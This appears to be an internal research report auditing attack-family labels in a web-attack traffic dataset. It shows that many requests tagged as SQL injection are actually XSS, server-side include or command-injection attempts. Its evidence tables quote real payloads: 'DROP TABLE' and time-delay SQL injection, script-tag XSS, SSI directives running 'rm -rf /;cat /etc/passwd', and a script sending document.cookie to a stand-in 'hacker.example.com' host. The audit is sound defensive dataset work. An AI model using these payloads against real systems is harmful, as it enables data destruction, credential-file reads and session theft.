# Step 6.10 Forensic Attack-Family Ground Truth and Dataset Audit

## 1. Executive Summary

During Step 6.9, pilot experiments across conditions E0–E5 were executed under the assumption that template groups `8645e83b81dd3304`, `f9ca5b682a2fe9a3`, and `f7a5a6e57b15fd31` represented pure SQL injection attack families.

A deep forensic inspection of the replayed packets and payloads in `experiment_discovery.pcap` and `experiment_acceptance.pcap` revealed that this assumption was fundamentally invalid:
- The template groups created by legacy clustering contain **visibly heterogeneous attack families** sharing the same endpoint and parameter schema.
- The stored `inferred_family: sql_injection` attribute in the dataset was derived from a coarse heuristic pattern that classified any request containing an apostrophe (`%27`), quotation mark (`%22`), or double-dash (`--`) as SQL injection.
- As a consequence, JavaScript URL injection, script-tag XSS, Server-Side Include (SSI) directives, command-execution directives, and arbitrary password strings were all grouped together and labeled as `sql_injection`.

This report provides the forensic evidence, decoding analysis, per-request attack family breakdown, and the established ground truth for all 60 requests in the discovery partition and 60 requests in the generalization validation partition.

---

## 2. Methodology and Audit Standards

1. **Exact Flow-Tuple Mapping:**
   Every request in `experiment_discovery.pcap` and `experiment_acceptance.pcap` was extracted using Scapy and mapped via its exact 5-tuple (`source_ip`, `source_port`, `destination_ip`, `destination_port`, `protocol`) and occurrence index to its ground-truth entry in `experiment_discovery_gt.json` and `experiment_acceptance_gt.json`.
   - **Verification:** 100% (60/60 discovery and 60/60 acceptance flows) matched their respective ground-truth records.
2. **Double-Decoding Analysis:**
   HTTP headers, query strings, and POST bodies were decoded across single and double URL-decoding layers to detect obfuscated and nested payloads (e.g. `%2522` $\rightarrow$ `%22` $\rightarrow$ `"`).
3. **Multi-Family Taxonomy:**
   Payloads were categorized based on strict syntax evidence:
   - `sql_injection`: Requires verifiable SQL syntax structure (e.g. `WAITFOR DELAY`, `DROP TABLE`, `DELETE FROM`, `UNION SELECT`, `SELECT ... FROM`, Boolean tautologies like `'1'='1'` or `'OR'a='a'`, or SQL comment delimiters `--`). An apostrophe alone inside natural text does NOT establish SQL injection.
   - `cross_site_scripting`: Requires verifiable script tags (`<script>`), JavaScript pseudo-protocols (`javascript:alert(...)`), DOM manipulation (`document.cookie`, `document.location`), or CSS JavaScript style execution.
   - `server_side_include`: Requires SSI syntax directives (`<!--#exec ...-->` or `<!--#include ...-->`).
   - `command_injection`: Requires explicit system execution commands or SSI exec directives executing binaries (`dir`, `ls`, `rm -rf`, `cat /etc/passwd`).
   - `other_malicious`: Test tokens or abnormal parameters that do not fit the standard web exploit classes (e.g. `'INJECTED_PARAM`).
   - `ambiguous_or_unclassified`: Quote manipulations or punctuation inserted into parameters without identifiable SQL syntax or execution grammar (e.g. `pwd=es'pec'ia/l`, `pwd=acontec'imie,nto`).

---

## 3. Investigation of Key Malicious Requests

### 3.1 Discovery Requests

| Request ID | Method & Path | Raw Decoded Payload Snippet | Forensic Analysis & Evidence | Assigned Classification |
| :--- | :--- | :--- | :--- | :--- |
| `attack_feedback_72066` | POST `/tienda1/publico/autenticar.jsp` | `pwd=es'pec'ia/l` | Spanish word *especial* with arbitrary apostrophes and slash inserted. No SQL keywords, no boolean logic, no comments. Original CSIC 2010 anomalous test record 953. | `ambiguous_or_unclassified` (Subtype: `unstructured_quote_manipulation`, Confidence: Low) |
| `attack_feedback_72413` | POST `/tienda1/publico/autenticar.jsp` | `pwd=...paros%22 style="background:url(javascript:alert('Paros'))"` | CSS style injection executing JavaScript via `javascript:alert('Paros')`. | `cross_site_scripting` (Subtype: `javascript_url_execution`, Confidence: High) |
| `attack_feedback_73175` | POST `/tienda1/publico/autenticar.jsp` | `login=<SCRIPT>alert("Paros");</SCRIPT>` | Classical script-tag reflected XSS payload targeting the login parameter. | `cross_site_scripting` (Subtype: `script_tag_injection`, Confidence: High) |
| `attack_feedback_73013` | POST `/tienda1/publico/autenticar.jsp` | `remember=off"><!--#EXEC cmd="dir "--><` | Server-Side Include command injection directive attempting to execute Windows shell `dir`. | `server_side_include` & `command_injection` (Subtype: `ssi_command_execution`, Confidence: High) |
| `attack_feedback_73328` | POST `/tienda1/publico/autenticar.jsp` | `remember=on<!--#exec cmd="rm -rf /;cat /etc/passwd" -->` | SSI command execution attempting Linux root deletion and `/etc/passwd` exfiltration. | `server_side_include` & `command_injection` (Subtype: `ssi_command_execution`, Confidence: High) |
| `attack_feedback_72168` | POST `/tienda1/publico/autenticar.jsp` | `modo=entrar'; DROP TABLE usuarios; SELECT * FROM datos WHERE nombre LIKE '%` | Stacked SQL statements dropping user table and exfiltrating data. | `sql_injection` (Subtype: `stacked_drop_table`, Confidence: High) |
| `attack_feedback_72865` | POST `/tienda1/publico/autenticar.jsp` | `login=dadang','0','0');waitfor delay '0:0:15';--` | Blind time-delay SQL injection with stacked statement and comment delimiter `--`. | `sql_injection` (Subtype: `time_based_delay`, Confidence: High) |

### 3.2 Generalization Validation Requests

| Request ID | Method & Path | Raw Decoded Payload Snippet | Forensic Analysis & Evidence | Assigned Classification |
| :--- | :--- | :--- | :--- | :--- |
| `attack_feedback_72314` | GET `/tienda1/publico/anadir.jsp` | `id=<SCRIPT>alert("Paros");</SCRIPT>` | Script tag injection into shopping cart item ID. | `cross_site_scripting` (Subtype: `script_tag_injection`, Confidence: High) |
| `attack_feedback_72358` | GET `/tienda1/publico/anadir.jsp` | `cantidad=paros%22 style="background:url(javascript:alert('Paros'))"` | CSS style JavaScript execution into shopping cart item quantity. | `cross_site_scripting` (Subtype: `javascript_url_execution`, Confidence: High) |
| `attack_feedback_73467` | GET `/tienda1/publico/anadir.jsp` | `id=sessionid=12312312& username=<script>document.location='http://hacker.example.com/cgi-bin/cookiesteal.cgi?'+ document.cookie</script>` | Cookie-stealing and location-hijacking DOM XSS payload. | `cross_site_scripting` (Subtype: `dom_cookie_theft`, Confidence: High) |
| `attack_feedback_72907` | GET `/tienda1/publico/anadir.jsp` | `nombre="><!--#EXEC cmd="dir "--><` | SSI command injection directive attempting to execute Windows shell `dir`. | `server_side_include` & `command_injection` (Subtype: `ssi_command_execution`, Confidence: High) |
| `attack_feedback_72000` | GET `/tienda1/publico/anadir.jsp` | `cantidad='; DROP TABLE usuarios; SELECT * FROM datos WHERE nombre LIKE '%` | Stacked SQL statements dropping table and querying data. | `sql_injection` (Subtype: `stacked_drop_table`, Confidence: High) |
| `attack_feedback_72203` | GET `/tienda1/publico/anadir.jsp` | `nombre=' AND '1'='1` | Boolean tautology injection into item name parameter. | `sql_injection` (Subtype: `boolean_tautology_and`, Confidence: High) |

---

## 4. Stratified Attack-Family Distribution

### 4.1 Discovery Partition (`f9ca5b682a2fe9a3`)
- **Total Requests Evaluated:** 60
  - **Benign Requests:** 30 (`label: benign`, `attack_family: benign`)
  - **Malicious Requests:** 30 (`label: malicious`)
- **Malicious Attack Family Breakdown:**
  - `ambiguous_or_unclassified`: **12 requests (40.0%)** — unstructured quote insertions (`es'pec'ia/l`, `,c'oraje`, `forzam'ie/n/to`).
  - `sql_injection`: **9 requests (30.0%)** — confirmed SQL injection expressions (`DROP TABLE`, `WAITFOR DELAY`, `'1'='1'`, `'OR'a='a'`).
  - `server_side_include`: **5 requests (16.7%)** — SSI include and exec directives (`dir`, `ls`, `rm -rf`).
  - `cross_site_scripting`: **3 requests (10.0%)** — script tags and JavaScript URLs.
  - `other_malicious`: **1 request (3.3%)** — synthetic `'INJECTED_PARAM` test token.

### 4.2 Generalization Validation Partition (`f7a5a6e57b15fd31`)
- **Total Requests Evaluated:** 60
  - **Benign Requests:** 30 (`label: benign`, `attack_family: benign`)
  - **Malicious Requests:** 30 (`label: malicious`)
- **Malicious Attack Family Breakdown:**
  - `sql_injection`: **16 requests (53.3%)** — confirmed SQL injection expressions (`DROP TABLE`, `DELETE FROM`, `WAITFOR DELAY`, `'1'='1'`, `'OR'a='a'`).
  - `cross_site_scripting`: **5 requests (16.7%)** — cookie theft, script tags, JavaScript URLs.
  - `server_side_include`: **5 requests (16.7%)** — SSI exec and include directives.
  - `ambiguous_or_unclassified`: **3 requests (10.0%)** — unstructured quote insertions.
  - `other_malicious`: **1 request (3.3%)** — synthetic test token.

---

## 5. Artifact Provenance and Location

The full per-request forensic annotations, including original binary labels, attack families, subtypes, evidence, and raw PCAP HTTP payloads, have been generated and saved to:
- `data/processed/research_v1/experiments/step6_10_family_ground_truth/discovery_family_gt.json`
- `data/processed/research_v1/experiments/step6_10_family_ground_truth/discovery_family_gt.jsonl`
- `data/processed/research_v1/experiments/step6_10_family_ground_truth/acceptance_family_gt.json`
- `data/processed/research_v1/experiments/step6_10_family_ground_truth/acceptance_family_gt.jsonl`

No final holdout data was accessed during this audit.

